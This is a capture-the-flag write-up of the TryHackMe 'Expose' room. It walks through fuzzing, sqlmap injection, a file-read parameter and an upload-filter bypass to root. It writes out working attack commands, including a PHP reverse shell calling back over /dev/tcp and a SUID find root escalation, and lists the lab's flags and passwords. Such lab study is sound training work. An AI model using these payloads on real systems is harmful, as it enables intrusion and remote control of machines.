# TryHackMe — Expose

> A box with too many services open, where each web page hides the next. The obvious `/admin` is a decoy. A bigger wordlist finds `/admin_101`, whose login is SQL-injectable. The database dump gives two hidden pages. One has a file-read parameter that leaks `/etc/passwd` and gives the user who unlocks the second, an upload form with only a JavaScript extension check. That gets a PHP shell as `www-data`, a world-readable SSH creds file gets the user, and SUID `find` gets root.

## Recon

Recon ran with my own tool, [soul-toolkit](https://github.com/Soulsagate/soul-toolkit) (`toolkit recon <target-ip> --room "Expose"`).

| Port | Service |
|---|---|
| 21/tcp | vsftpd 3.0.3, anonymous login allowed but the root is empty |
| 22/tcp | OpenSSH 8.2p1 (Ubuntu) |
| 53/tcp | ISC BIND 9.16.1 |
| 1337/tcp | Apache 2.4.41, title "EXPOSED", phpMyAdmin under `/phpmyadmin` |
| 1883/tcp | MQTT (open in the full sweep, filtered on the version scan, and not needed) |

The searchsploit hits for Apache were all version-range noise.

## The decoy and the real admin panel

`common.txt` found `/admin/`. Its login form has no `action` and nothing behind it, so it's a decoy. The DirBuster medium list found nothing new either. `raft-large-directories.txt` did:

```bash
ffuf -u http://<target-ip>:1337/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-large-directories.txt -mc 200,301,302 -t 50
# admin_101   [Status: 301]
```

`/admin_101/` has a working login with the username pre-filled as `hacker@root.thm`. jQuery posts it through `$.ajax` to a PHP endpoint, which the page source names in its `url:` field.

## SQL injection → the config table

The `email` parameter is injectable:

```bash
sqlmap -u "http://<target-ip>:1337/admin_101/<ajax-endpoint>" --data "email=hacker@root.thm&password=test" -p email --batch --dbs
sqlmap -u "http://<target-ip>:1337/admin_101/<ajax-endpoint>" --data "email=hacker@root.thm&password=test" -p email --batch -D expose --dump
```

The `expose.config` table maps hidden pages to their passwords:

| url | password |
|---|---|
| `/file1010111/index.php` | MD5 `69c66901…` → `easytohack` (sqlmap cracked it) |
| `/upload-cv00101011/index.php` | "ONLY ACCESSIBLE THROUGH USERNAME STARTING WITH Z" |

## File read → the Z user

`/file1010111/` accepts `easytohack`. The page then hints at fuzzing parameters: *"Try file or view as GET parameters?"* `file` reads local files:

```bash
curl -s -c cj.txt -b cj.txt -d 'password=easytohack' "http://<target-ip>:1337/file1010111/index.php?file=/etc/passwd" | grep -E 'sh$'
# root, ubuntu, zeamkish
```

The user starting with Z is **zeamkish**, and that's the password for the upload page.

## Upload filter bypass → www-data

`/upload-cv00101011/` only allows `.png`/`.jpg`, but that check exists only in a JavaScript `validate()` function on the form. Posting the file directly with curl skips it:

```bash
LH=$(ip -4 -o addr show thm0 | awk '{print $4}' | cut -d/ -f1)
cat > shell.php <<EOF
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/$LH/4444 0>&1'"); ?>
EOF
curl -s -b cj2.txt -c cj2.txt -F 'password=zeamkish' -F 'file=@shell.php' http://<target-ip>:1337/upload-cv00101011/index.php
```

The response says "File uploaded successfully! Maybe look in source code to see the path". A hidden `<span>` gives the folder as `upload_thm_1001`. Requesting `/upload-cv00101011/upload_thm_1001/shell.php` runs the shell.

**On my side:** the callback didn't arrive at first. `tcpdump -ni thm0 tcp port 4444` showed the target's SYNs reaching me, so the target was fine, and my own nftables `inet filter input` chain (`policy drop`) was dropping them. An `iptables` rule doesn't help there. This did:

```bash
sudo nft insert rule inet filter input iifname "thm0" tcp dport 4444 accept
```

## www-data → zeamkish

`/home/zeamkish/ssh_creds.txt` is owned by root but readable by everyone:

```
SSH CREDS
zeamkish
easytohack@123
```

```bash
ssh zeamkish@<target-ip>
cat ~/flag.txt
```

## Root: SUID find

`toolkit privesc` (and a plain `find / -perm -4000`) found two non-standard SUID binaries, `/usr/bin/find` and `/usr/bin/nano`. The `find` one is a one-liner from GTFOBins:

```bash
find . -exec /bin/sh -p \; -quit
id    # euid=0(root)
cat /root/flag.txt
```

`-p` stops `sh` from dropping its effective UID. The toolkit also flagged PwnKit, Baron Samedit and Dirty Pipe from version numbers alone. None of them were needed.

## Answers

| Question | Answer |
|---|---|
| User flag | `THM{USER_FLAG_1231_EXPOSE}` |
| Root flag | `THM{ROOT_EXPOSED_1001}` |

## Takeaways

- **Try a different wordlist before you give up on a web server.** The real panel was in raft-large but not in common.txt or the DirBuster medium list.
- **A login form with no `action` is a decoy.** Read the source before you attack it.
- **Client-side validation isn't validation.** The extension check only ran in the browser. Curl, or Burp, sends whatever it likes.
- **Data in a database can be a map.** The config table held the paths and passwords for every other step.
- **Debug a reverse shell from both ends.** tcpdump on the VPN interface tells you right away whether the target is calling back and your own firewall is eating it.
- **World-readable creds files and SUID GTFOBins binaries** are still the classic quick wins on an easy Linux box.
